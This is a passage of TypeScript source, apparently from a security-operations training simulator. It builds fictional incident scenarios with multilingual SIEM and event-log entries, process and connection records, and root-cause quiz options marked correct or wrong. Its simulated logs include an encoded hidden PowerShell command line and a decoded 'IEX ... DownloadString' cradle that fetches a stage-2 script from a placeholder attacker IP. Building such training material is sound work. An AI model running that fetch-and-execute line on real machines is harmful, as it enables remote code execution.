          severity: 'High',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `DLP Policy Alert: 340 MB dokumen internal diunggah ke cloud non-korporat ${extDomain} (${extIp}).`,
            `DLP Policy Alert: 340 MB of internal documents uploaded to personal SaaS ${extDomain} (${extIp}).`,
            `DLP警告: 340MBの社内資料が個人クラウド ${extDomain} へ送信中。`,
            `DLP 策略告警：340 MB 内部文档正被上传至非公司云盘 ${extDomain} (${extIp})。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Application',
          level: 'Warning',
          eventId: '4105',
          source: 'NusaDLP-Agent',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          processName: 'DropSyncPersonal.exe',
          pid,
          summary: L(
            `Pelanggaran Shadow IT: DropSyncPersonal.exe mengunggah berkas kontrak/desain ke ${extDomain}.`,
            `Shadow IT violation: DropSyncPersonal.exe syncing corporate folders to ${extDomain}.`,
            `シャドーIT違反: DropSyncPersonal.exe が社内フォルダを外部同期中。`,
            `影子 IT 违规：DropSyncPersonal.exe 正在外传公司文件夹至 ${extDomain}。`,
          ),
          detail: L(
            `PID: ${pid} | Binary: C:\\Users\\${user.username}\\AppData\\Local\\DropSyncPersonal.exe | Dest: ${extDomain} (${extIp})`,
            `PID: ${pid} | Binary: C:\\Users\\${user.username}\\AppData\\Local\\DropSyncPersonal.exe | Dest: ${extDomain} (${extIp})`,
            `PID: ${pid} | 宛先: ${extDomain} (${extIp})`,
            `PID: ${pid} | 目标: ${extDomain} (${extIp})`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      process: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        pid,
        name: 'DropSyncPersonal.exe',
        user: user.username,
        cpuPct: 19,
        memMb: 162,
        commandLine: `DropSyncPersonal.exe --sync C:\\WorkDocs --remote https://${extDomain}`,
        signed: false,
        suspicious: true,
        status: 'Running',
        incidentId: code,
      },
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'DropSyncPersonal.exe',
        localPort: 57120,
        remoteIp: extIp,
        remotePort: 443,
        domain: extDomain,
        protocol: 'HTTPS',
        bytesOutKb: 3480,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 27. MISCONFIGURED CLOUD STORAGE & PUBLIC DATA LEAK
  // ---------------------------------------------------------------------------
  if (preset === 'cloud_storage_misconfig') {
    const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds, ['hrd_pc_01', 'finance_pc_03', 'marketing_pc_03']);
    const bucketName = 'nusa-corp-backups-pub';
    return {
      incident: baseCase({
        title: L(
          `Misconfigured Cloud Storage: Bucket "${bucketName}" Terbuka Publik & Bocor!`,
          `Misconfigured Cloud Storage: Public Bucket "${bucketName}" Data Leak!`,
          `クラウドストレージ設定不備: "${bucketName}" 公開データ漏洩！`,
          `云存储配置错误：存储桶 "${bucketName}" 公开暴露导致数据泄露！`,
        ),
        summary: L(
          `Cloud Security Posture Monitor mendeteksi ACL bucket "${bucketName}" diubah menjadi Public-Read oleh konfigurasi dari ${ep.hostname}, dan scraper eksternal (${extIp}) mulai mengunduh arsip.`,
          `Cloud Posture Monitor detected bucket "${bucketName}" ACL switched to Public-Read from ${ep.hostname}, with external scraper ${extIp} already downloading archives.`,
          `クラウド監視がバケット "${bucketName}" の公開設定変更と外部IP ${extIp} による大量取得を検知。`,
          `云安全态势监控发现存储桶 "${bucketName}" 被设为公开可读，外部爬虫 ${extIp} 正在批量下载公司备份。`,
        ),
        severity: 'Critical',
        urgency: 'Critical',
        difficulty: 'L2',
        ep,
        username: user.username,
        sourceIp: extIp,
        scopeAssets: [`Cloud Bucket: ${bucketName}`, ep.hostname, user.username],
        iocs: [bucketName, 'ACL:public-read', extIp, 'EVT-6012'],
        recommendEscalate: true,
        requiresIpBlock: true,
        requiresPersistenceRemoval: true,
        requiresIsolate: false,
        rootCauseOptions: [
          {
            id: 'rc_cloud_ok',
            label: L(
              `Salah konfigurasi ACL Cloud Storage ("${bucketName}" = Public-Read) memungkinkan IP eksternal ${extIp} mengunduh arsip sensitif tanpa autentikasi.`,
              `Misconfigured Cloud Storage ACL ("${bucketName}" set to Public-Read) allowed external IP ${extIp} to scrape sensitive archives without auth.`,
              `クラウドバケット "${bucketName}" の公開ACL設定不備により ${extIp} から機密アーカイブが漏洩した。`,
              `云存储桶 "${bucketName}" 的访问控制列表误配置为公开可读，导致外部 IP ${extIp} 免认证批量下载敏感归档。`,
            ),
            correct: true,
          },
          {
            id: 'rc_cloud_w1',
            label: L('Kabel LAN switch port mengalami duplex mismatch.', 'LAN switch port experienced duplex mismatch.', 'スイッチポートのデュプレックス不一致。', '交换机网口双工模式不匹配。'),
            correct: false,
          },
          {
            id: 'rc_cloud_w2',
            label: L('False positive dari situs web company profile publik.', 'False positive from the public corporate marketing website.', '公開コーポレートサイトによる誤検知。', '公司公开官网访问引发的误报。'),
            correct: false,
          },
        ],
        timelineFirst: `[CSPM] Bucket "${bucketName}" exposed as Public-Read; external scraping from ${extIp}.`,
      }),
      siemEntries: [
        {
          timestamp: tMinus4,
          eventId: 'EVT-6012',
          category: 'policy',
          severity: 'High',
          sourceIp: ep.ip,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: user.username,
          summary: L(
            `Kebijakan ACL bucket "${bucketName}" diubah ke "public-read" oleh sesi CLI dari ${ep.hostname}.`,
            `Bucket "${bucketName}" ACL policy changed to "public-read" via CLI from ${ep.hostname}.`,
            `${ep.hostname} のCLI操作で "${bucketName}" のACLがpublic-readへ変更されました。`,
            `${ep.hostname} 通过 CLI 将存储桶 "${bucketName}" 的权限策略修改为 "public-read"。`,
          ),
          incidentId: code,
        },
        {
          timestamp: officeTime,
          eventId: 'EVT-5156',
          category: 'network',
          severity: 'Critical',
          sourceIp: extIp,
          targetHost: ep.hostname,
          targetDeviceId: ep.deviceId,
          user: 'ANONYMOUS_PUBLIC',
          summary: L(
            `Kebocoran Data: 184 permintaan GET anonim dari ${extIp} mengunduh berkas di "${bucketName}".`,
            `Data Leak: 184 anonymous GET requests from ${extIp} downloading objects from "${bucketName}".`,
            `データ漏洩: ${extIp} から "${bucketName}" へ184件の匿名GET取得を検出。`,
            `数据泄露告警：来自 ${extIp} 的 184 次匿名 GET 请求正在下载 "${bucketName}" 内的备份对象。`,
          ),
          incidentId: code,
        },
      ],
      eventEntries: [
        {
          timestamp: officeTime,
          channel: 'Security',
          level: 'Critical',
          eventId: '6012',
          source: 'NusaCloud-Audit',
          host: ep.hostname,
          deviceId: ep.deviceId,
          user: user.username,
          sourceIp: extIp,
          summary: L(
            `Cloud Bucket "${bucketName}" terekspos publik — akses anonim aktif dari ${extIp}.`,
            `Cloud Bucket "${bucketName}" publicly exposed — active anonymous downloads from ${extIp}.`,
            `クラウドバケット "${bucketName}" が外部公開状態 — ${extIp} から取得中。`,
            `云存储桶 "${bucketName}" 对公网暴露，${extIp} 正在匿名拉取数据。`,
          ),
          detail: L(
            `Bucket: s3://${bucketName}/payroll_2026/ | ACL: AllUsers=READ | ScraperIP: ${extIp} (${extGeo})`,
            `Bucket: s3://${bucketName}/payroll_2026/ | ACL: AllUsers=READ | ScraperIP: ${extIp} (${extGeo})`,
            `バケット: s3://${bucketName}/payroll_2026/ | ACL: AllUsers=READ | 取得元: ${extIp}`,
            `存储桶: s3://${bucketName}/payroll_2026/ | ACL: AllUsers=READ | 下载源 IP: ${extIp}`,
          ),
          suspicious: true,
          collectedAsEvidence: false,
          incidentId: code,
        },
      ],
      connection: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        processName: 'NusaCloud-StorageGW',
        localPort: 443,
        remoteIp: extIp,
        remotePort: 59104,
        domain: `${bucketName}.cloud-storage.local`,
        protocol: 'HTTPS',
        bytesOutKb: 6420,
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
      persistence: {
        deviceId: ep.deviceId,
        hostname: ep.hostname,
        kind: 'cloud_acl',
        name: `Public ACL: ${bucketName}`,
        location: `Cloud Storage Policy (s3://${bucketName})`,
        detail: L(
          'Aturan ACL publik (AllUsers=READ) mengekspos arsip perusahaan ke internet terbuka. Cabut ACL publik ini!',
          'Public ACL rule (AllUsers=READ) exposes corporate archives to the open internet. Revoke this public ACL!',
          '公開ACL (AllUsers=READ) により社内アーカイブが外部公開中。直ちに解除してください。',
          '公开访问策略 (AllUsers=READ) 将公司备份暴露至公网，请立即撤销！',
        ),
        suspicious: true,
        status: 'Active',
        incidentId: code,
      },
    };
  }

  // ---------------------------------------------------------------------------
  // 28. DEFAULT: MALWARE DROPPER & ENCODED POWERSHELL C2 (malware_invoice)
  // ---------------------------------------------------------------------------
  const { ep, user } = pickTargetEndpoint(endpoints, users, busyDeviceIds, ['marketing_pc_01', 'marketing_pc_04', 'hrd_pc_02']);
  return {
    incident: baseCase({
      title: L(
        `Malware Trojan.InvoiceDropper & PowerShell C2 di ${ep.hostname}`,
        `Trojan.InvoiceDropper & Encoded PowerShell C2 on ${ep.hostname}`,
        `${ep.hostname} トロイの木馬 & 不審なPowerShell C2通信`,
        `${ep.hostname} 检测到木马 Trojan.InvoiceDropper 与加密 PowerShell 外连`,
      ),
      summary: L(
        `Lampiran faktur palsu (Invoice_Vendor_Q4.pdf.exe) mengeksekusi PowerShell terenkripsi (PID ${pid}) dan mengirim beacon ke ${extIp}:443. Kumpulkan bukti di SIEM & Event Viewer, karantina & hentikan proses/koneksi di EDR, lalu isolasi di IR.`,
        `Fake vendor invoice (Invoice_Vendor_Q4.pdf.exe) spawned encoded PowerShell (PID ${pid}) beaconing to ${extIp}:443. Collect SIEM/Event Viewer evidence, quarantine & block in EDR, then isolate in IR.`,
        `偽の請求書ファイルが暗号化PowerShell (PID ${pid}) を起動し ${extIp}:443 へ通信中。SIEM/イベントログで証拠収集し、EDRで隔離・遮断後にIRで封じ込め。`,
        `伪造发票附件启动了加密 PowerShell (PID ${pid}) 并向 ${extIp}:443 发送信标。请先在 SIEM/事件查看器收集证据，在 EDR 隔离查杀并阻断连接，再于事件响应中隔离主机。`,
      ),
      severity: 'Critical',
      urgency: 'Critical',
      difficulty: 'L1',
      ep,
      username: user.username,
      sourceIp: extIp,
      scopeAssets: [ep.hostname, user.username, 'Invoice_Vendor_Q4.pdf.exe'],
      iocs: [extIp, 'Invoice_Vendor_Q4.pdf.exe', `powershell.exe (PID ${pid})`, `SHA256:${sha.slice(0, 12)}...`, 'EVT-1116'],
      requiresQuarantine: true,
      requiresIpBlock: true,
      requiresProcessKill: true,
      requiresIsolate: true,
      rootCauseOptions: [
        {
          id: 'rc_inv_correct',
          label: L(
            `Eksekusi lampiran palsu Invoice_Vendor_Q4.pdf.exe yang memicu PowerShell terenkripsi & beacon C2 ke ${extIp}.`,
            `Execution of fake attachment Invoice_Vendor_Q4.pdf.exe spawning encoded PowerShell & C2 beacon to ${extIp}.`,
            `偽添付ファイル Invoice_Vendor_Q4.pdf.exe の実行によりPowerShell経由で ${extIp} へC2通信。`,
            `运行伪造附件 Invoice_Vendor_Q4.pdf.exe 触发加密 PowerShell 并向 ${extIp} 建立 C2 通信。`,
          ),
          correct: true,
        },
        {
          id: 'rc_inv_wrong1',
          label: L(
            'Skrip instalasi resmi DataPulse Studio dari System Admin.',
            'Official DataPulse Studio deployment script pushed by System Admin.',
            'システム管理からの公式DataPulse Studio配布スクリプト。',
            '系统管理员推送的官方 DataPulse Studio 安装脚本。',
          ),
          correct: false,
        },
        {
          id: 'rc_inv_wrong2',
          label: L(
            'Kegagalan memori RAM DIMM B2 yang memicu crash browser.',
            'Hardware RAM DIMM B2 fault causing a browser crash.',
            'RAMメモリ(DIMM B2)障害によるブラウザクラッシュ。',
            'RAM 内存条故障引发浏览器崩溃。',
          ),
          correct: false,
        },
      ],
      timelineFirst: `[EDR] Trojan.InvoiceDropper.A & encoded PowerShell flagged on ${ep.hostname}.`,
    }),
    siemEntries: [
      {
        timestamp: tMinus2,
        eventId: 'EVT-1116',
        category: 'malware',
        severity: 'Critical',
        sourceIp: extIp,
        targetHost: ep.hostname,
        targetDeviceId: ep.deviceId,
        user: user.username,
        summary: L(
          'NusaShield mendeteksi Trojan.InvoiceDropper mencoba eksekusi PowerShell terenkripsi.',
          'NusaShield detected Trojan.InvoiceDropper spawning encoded PowerShell.',
          'NusaShieldが Trojan.InvoiceDropper による暗号化PowerShell実行を検出。',
          'NusaShield 检测到 Trojan.InvoiceDropper 启动加密 PowerShell。',
        ),
        incidentId: code,
      },
      {
        timestamp: officeTime,
        eventId: 'EVT-5156',
        category: 'network',
        severity: 'High',
        sourceIp: extIp,
        targetHost: ep.hostname,
        targetDeviceId: ep.deviceId,
        user: user.username,
        summary: L(
          `Beacon HTTPS berkala terdeteksi dari powershell.exe (PID ${pid}) ke ${extIp}:443.`,
          `Periodic HTTPS C2 beacon from powershell.exe (PID ${pid}) to ${extIp}:443.`,
          `powershell.exe (PID ${pid}) から ${extIp}:443 への定期HTTPS C2ビーコン検出。`,
          `检测到 powershell.exe (PID ${pid}) 向 ${extIp}:443 发送周期性 HTTPS C2 信标。`,
        ),
        incidentId: code,
      },
    ],
    eventEntries: [
      {
        timestamp: tMinus2,
        channel: 'Security',
        level: 'Critical',
        eventId: '4688',
        source: 'Security-Auditing',
        host: ep.hostname,
        deviceId: ep.deviceId,
        user: user.username,
        sourceIp: extIp,
        processName: 'powershell.exe',
        pid,
        sha256: sha,
        summary: L(
          'Proses mencurigakan: powershell.exe -NoP -W Hidden -Enc JABjAD0ATgBlAHcA...',
          'Suspicious process: powershell.exe -NoP -W Hidden -Enc JABjAD0ATgBlAHcA...',
          '不審なプロセス生成: powershell.exe -NoP -W Hidden -Enc ...',
          '可疑进程创建：powershell.exe -NoP -W Hidden -Enc ...',
        ),
        detail: L(
          `Parent: Invoice_Vendor_Q4.pdf.exe | PID: ${pid} | SHA-256: ${sha} | Remote C2: ${extIp}:443`,
          `Parent: Invoice_Vendor_Q4.pdf.exe | PID: ${pid} | SHA-256: ${sha} | Remote C2: ${extIp}:443`,
          `親プロセス: Invoice_Vendor_Q4.pdf.exe | PID: ${pid} | SHA-256: ${sha} | 宛先: ${extIp}:443`,
          `父进程: Invoice_Vendor_Q4.pdf.exe | PID: ${pid} | SHA-256: ${sha} | 远端 C2: ${extIp}:443`,
        ),
        suspicious: true,
        collectedAsEvidence: false,
        incidentId: code,
      },
      {
        timestamp: officeTime,
        channel: 'Application',
        level: 'Error',
        eventId: '4104',
        source: 'PowerShell-Operational',
        host: ep.hostname,
        deviceId: ep.deviceId,
        user: user.username,
        processName: 'powershell.exe',
        pid,
        summary: L(
          `ScriptBlock Logging: Mencoba mengunduh payload tahap-2 dari ${extIp}.`,
          `ScriptBlock Logging: Attempted stage-2 payload download from ${extIp}.`,
          `ScriptBlockログ: ${extIp} からの第2段階ペイロード取得試行を検知。`,
          `ScriptBlock 日志：尝试从 ${extIp} 下载二阶段恶意载荷。`,
        ),
        detail: L(
          `Decoded Payload: IEX (New-Object Net.WebClient).DownloadString("https://${extIp}/stage2.ps1")`,
          `Decoded Payload: IEX (New-Object Net.WebClient).DownloadString("https://${extIp}/stage2.ps1")`,
          `デコード結果: IEX (New-Object Net.WebClient).DownloadString("https://${extIp}/stage2.ps1")`,
          `解码载荷：IEX (New-Object Net.WebClient).DownloadString("https://${extIp}/stage2.ps1")`,
        ),
        suspicious: true,
        collectedAsEvidence: false,
        incidentId: code,
      },
    ],
    malware: {
      deviceId: ep.deviceId,
      hostname: ep.hostname,
      threatName: 'Trojan.InvoiceDropper.A',
      filePath: `C:\\Users\\${ep.ownerName.replace(/\s+/g, '')}\\Downloads\\Invoice_Vendor_Q4.pdf.exe`,
      sha256: sha,
      severity: 'Critical',
      detectedAt: officeTime,
      status: 'Active',
      incidentId: code,
    },
    process: {
      deviceId: ep.deviceId,
      hostname: ep.hostname,
      pid,
      name: 'powershell.exe',
      user: user.username,
      cpuPct: 44,
      memMb: 218,
      commandLine: 'powershell.exe -NoP -W Hidden -Enc JABjAD0ATgBlAHcA...',
      signed: false,
      suspicious: true,
      status: 'Running',
      incidentId: code,
    },
    connection: {
      deviceId: ep.deviceId,
      hostname: ep.hostname,
      processName: 'powershell.exe',
      localPort: 53810,
      remoteIp: extIp,
      remotePort: 443,
      domain: extDomain,
      protocol: 'HTTPS',
      bytesOutKb: 1420,
      suspicious: true,
      status: 'Active',
      incidentId: code,
    },
  };
}

function i18nHint(dept: LocalizedText): string {
  return dept.id || dept.en;
}

export function createInitialChainSpec(
  chainSeq: number,
  endpoints: ManagedEndpoint[],
  users: ManagedUserAccount[],
): { firstPreset: CyberScenarioId; chain: ChainSpec; templateName: LocalizedText } {
  const tpl = INCIDENT_CHAIN_TEMPLATES[chainSeq % INCIDENT_CHAIN_TEMPLATES.length];
  const ep = pick(endpoints);
  const usr = users.find((u) => u.deviceId === ep.deviceId);
  const attacker = pick(EXTERNAL_ATTACKER_IPS);
  const domain = pick(MALICIOUS_DOMAINS);
  return {
    firstPreset: tpl.stages[0],
    templateName: tpl.name,
    chain: {
      chainId: `CHAIN-${String(chainSeq).padStart(2, '0')}`,
      stage: 1,
      total: tpl.stages.length,
      nextPreset: tpl.stages[1],
      context: {
        originHost: ep.hostname,
        originUser: usr?.username ?? ep.ownerName.toLowerCase().replace(/\s+/g, '.'),
        attackerIp: attacker.ip,
        attackerDomain: domain,
      },
    },
  };
}

export function getNextChainStagePreset(chainId: string, currentStage: number): CyberScenarioId | undefined {
  const idx = Math.max(0, parseInt(chainId.replace(/\D/g, ''), 10) || 0);
  const tpl = INCIDENT_CHAIN_TEMPLATES[idx % INCIDENT_CHAIN_TEMPLATES.length];
  return tpl.stages[currentStage]; // currentStage is 1-based, so index 1 = stage 2, index 2 = stage 3
}
